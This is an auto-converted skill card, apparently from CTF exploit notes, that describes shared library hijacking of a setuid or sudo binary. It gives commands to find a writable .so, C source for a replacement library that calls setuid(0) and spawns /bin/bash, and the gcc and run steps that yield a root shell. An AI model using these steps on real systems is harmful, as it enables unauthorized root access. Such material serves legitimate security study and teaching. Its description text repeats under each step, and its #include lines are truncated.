---
id: challenge-shared-library-hijacking-2de4f3
name: shared library hijacking
description: When we find the binary file as setuid or sudo command, check the strings of the binary file. If the binary file uses a shared library (e.g. foo.so) and this library can be modified, we can update it and get a root shell.
category: pwn
triggers: [shared library hijacking, general, unknown, shared, library, hijacking]
tools: [gdb, strings, file, strace]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-8ec7207c19f5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# shared library hijacking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-8ec7207c19f5.json` (`TECH-2A2ED3C0D841D669`)
**Source validation:** `imported`

## When to use

- shared library hijacking
- general
- Unknown

## Steps

### 1. Investigation

When we find the binary file as setuid or sudo command, check the strings of the binary file. If the binary file uses a shared library (e.g. foo.so) and this library can be modified, we can update it and get a root shell.

```bash
strings ./example
strace ./example
gdb ./example

...
foo.so
...
```

### 2. Investigation (command 2)

When we find the binary file as setuid or sudo command, check the strings of the binary file. If the binary file uses a shared library (e.g. foo.so) and this library can be modified, we can update it and get a root shell.

```bash
find / -type f -name "foo.so" 2>/dev/null
ls -al /path/to/foo.so

drwxrwxrwx 1 user user 64 Dec 15 09:13 foo.so
```

### 3. Exploitation

Create "foo.c". Then compile it to shared object. Put the shared file to /path/to/foo.so . Now run the binary. We should get a root shell.

```bash
#include 
#include 

void foo() {
    setuid(0);
    setgid(0);
    system("/bin/bash -i");
}
```

### 4. Exploitation (command 2)

Create "foo.c". Then compile it to shared object. Put the shared file to /path/to/foo.so . Now run the binary. We should get a root shell.

```bash
gcc -shared -fPIC -nostartfiles -o foo.so foo.c
```

### 5. Exploitation (command 3)

Create "foo.c". Then compile it to shared object. Put the shared file to /path/to/foo.so . Now run the binary. We should get a root shell.

```bash
./example
# or
sudo ./example
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
